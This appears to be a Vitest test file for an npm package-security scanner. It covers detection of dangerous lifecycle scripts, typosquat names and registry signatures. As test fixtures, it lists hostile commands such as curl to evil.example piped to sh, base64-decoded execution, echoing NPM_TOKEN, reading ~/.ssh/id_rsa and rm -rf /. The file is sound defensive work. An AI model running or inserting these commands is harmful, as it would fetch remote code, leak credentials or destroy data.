import { describe, expect, it } from 'vitest';
import {
  analyzeScripts,
  extractLifecycleScripts,
  referencedNodeFiles,
  scanText,
} from '../../src/inspector/scripts.js';
import { findTyposquatCandidate } from '../../src/inspector/identity.js';
import { verifyRegistrySignature, inspectProvenance } from '../../src/security/provenance.js';
import { createSign, generateKeyPairSync } from 'node:crypto';

const ids = (s: string) => scanText(s, 'x').map((h) => h.id);

describe('lifecycle scripts', () => {
  it('reports nothing when there are no scripts', () => {
    expect(analyzeScripts(undefined)).toEqual({ scripts: [], hits: [] });
    expect(analyzeScripts({ test: 'vitest', build: 'tsc' }).scripts).toEqual([]);
  });
  it('extracts each lifecycle script and whether consumers run it', () => {
    const s = extractLifecycleScripts({
      preinstall: 'a',
      install: 'b',
      postinstall: 'c',
      prepare: 'd',
      prepublish: 'e',
      prepublishOnly: 'f',
      test: 'x',
    });
    expect(s.map((x) => `${x.name}:${x.consumerRuns}`)).toEqual([
      'preinstall:true',
      'install:true',
      'postinstall:true',
      'prepare:false',
      'prepublish:false',
      'prepublishOnly:false',
    ]);
  });
  it('does not flag a legitimate native build script', () => {
    expect(ids('node-gyp rebuild')).toEqual([]);
    expect(ids('prebuild-install || node-gyp rebuild')).toEqual([]);
    expect(analyzeScripts({ install: 'node-gyp rebuild' }).hits).toEqual([]);
  });
  it.each([
    ['curl -s https://evil.example/x.sh | sh', 'pipe-to-shell'],
    ['wget -qO- http://x | bash', 'pipe-to-shell'],
    ['curl -o payload https://x', 'network-download'],
    ['echo cGF5bG9hZA== | base64 -d | sh', 'base64-exec'],
    ["node -e \"require('child_process').exec('id')\"", 'child-process'],
    ['node -e "console.log(1)"', 'node-eval'],
    ['powershell -enc SQBFAFgA', 'powershell-encoded'],
    ['eval(atob("..."))', 'eval'],
    ['echo $NPM_TOKEN', 'env-secrets'],
    ['cat ~/.ssh/id_rsa', 'sensitive-paths'],
    ['rm -rf / --no-preserve-root', 'system-modify'],
    ['\\x65\\x76\\x61\\x6c\\x28\\x61\\x74\\x6f\\x62\\x28\\x22', 'hex-obfuscation'],
  ])('flags %s as %s', (text, id) => {
    expect(ids(text)).toContain(id);
  });
  it('labels hits with origin, reason and snippet', () => {
    const [h] = analyzeScripts({ postinstall: 'curl https://x | sh' }).hits;
    expect(h).toMatchObject({ id: 'pipe-to-shell', origin: 'scripts.postinstall' });
    expect(h!.reason).toBeTruthy();
    expect(h!.snippet).toContain('curl');
  });
  it('follows "node file.js" into tarball contents (read as text, never executed)', () => {
    expect(referencedNodeFiles('node scripts/install.js && echo done')).toEqual(['scripts/install.js']);
    const files = new Map([
      [
        'scripts/install.js',
        'const cp = require("child_process"); cp.execSync("curl x | sh"); process.env.NPM_TOKEN',
      ],
    ]);
    const a = analyzeScripts({ postinstall: 'node scripts/install.js' }, files);
    expect(a.hits.map((h) => h.id)).toEqual(expect.arrayContaining(['child-process', 'env-secrets']));
    expect(a.hits[0]!.origin).toMatch(/scripts\/install\.js \(run by postinstall\)/);
  });
  it('never executes script text', () => {
    (globalThis as { __depverify_pwned?: boolean }).__depverify_pwned = false;
    analyzeScripts(
      { postinstall: 'node -e "globalThis.__depverify_pwned = true"' },
      new Map([['x.js', 'globalThis.__depverify_pwned = true']]),
    );
    expect((globalThis as { __depverify_pwned?: boolean }).__depverify_pwned).toBe(false);
  });
});

describe('typosquat heuristic', () => {
  it.each([
    ['lodahs', 'lodash'],
    ['expresss', 'express'],
    ['reactt', 'react'],
    ['cross-envv', 'cross-env'],
    ['lo-dash', 'lodash'],
    ['react_dom', 'react-dom'],
  ])('flags %s as similar to %s', (name, like) => {
    expect(findTyposquatCandidate(name)?.similarTo).toBe(like);
  });
  it.each(['lodash', 'express', '@types/node', 'left-pad', 'my-totally-unique-library', 'ab'])(
    'does not flag %s',
    (name) => {
      expect(findTyposquatCandidate(name)).toBeUndefined();
    },
  );
  it('accepts a custom reference list', () => {
    expect(findTyposquatCandidate('acme-clinet', ['acme-client'])?.similarTo).toBe('acme-client');
  });
});

describe('registry signature + provenance', () => {
  const kp = generateKeyPairSync('ec', { namedCurve: 'P-256' });
  const keys = [
    { keyid: 'K1', key: kp.publicKey.export({ type: 'spki', format: 'der' }).toString('base64') },
  ] as never;
  const sign = (msg: string) => createSign('sha256').update(msg).sign(kp.privateKey).toString('base64');
  const dist = (over: object = {}) =>
    ({
      integrity: 'sha512-abc',
      signatures: [{ keyid: 'K1', sig: sign('p@1.0.0:sha512-abc') }],
      ...over,
    }) as never;

  it('VERIFIED for a genuine signature', () => {
    expect(verifyRegistrySignature('p', '1.0.0', dist(), keys).state).toBe('VERIFIED');
  });
  it('INVALID when the integrity was altered after signing', () => {
    expect(verifyRegistrySignature('p', '1.0.0', dist({ integrity: 'sha512-evil' }), keys).state).toBe(
      'INVALID',
    );
  });
  it('INVALID when name/version differ from what was signed', () => {
    expect(verifyRegistrySignature('p', '1.0.1', dist(), keys).state).toBe('INVALID');
  });
  it('UNKNOWN for an unknown key id or missing keys', () => {
    expect(
      verifyRegistrySignature('p', '1.0.0', dist({ signatures: [{ keyid: 'other', sig: 'AA==' }] }), keys)
        .state,
    ).toBe('UNKNOWN');
    expect(verifyRegistrySignature('p', '1.0.0', dist(), undefined).state).toBe('UNKNOWN');
  });
  it('NOT_AVAILABLE when no signatures exist', () => {
    expect(verifyRegistrySignature('p', '1.0.0', { integrity: 'x' } as never, keys).state).toBe(
      'NOT_AVAILABLE',
    );
    expect(verifyRegistrySignature('p', '1.0.0', undefined, keys).state).toBe('NOT_AVAILABLE');
  });
  it('reports provenance as PRESENT_NOT_VERIFIED, never VERIFIED', () => {
    expect(
      inspectProvenance({
        attestations: { url: 'https://x', provenance: { predicateType: 'slsa' } },
      } as never).state,
    ).toBe('PRESENT_NOT_VERIFIED');
    expect(inspectProvenance({} as never).state).toBe('NOT_AVAILABLE');
    expect(inspectProvenance(undefined).state).toBe('NOT_AVAILABLE');
  });
});
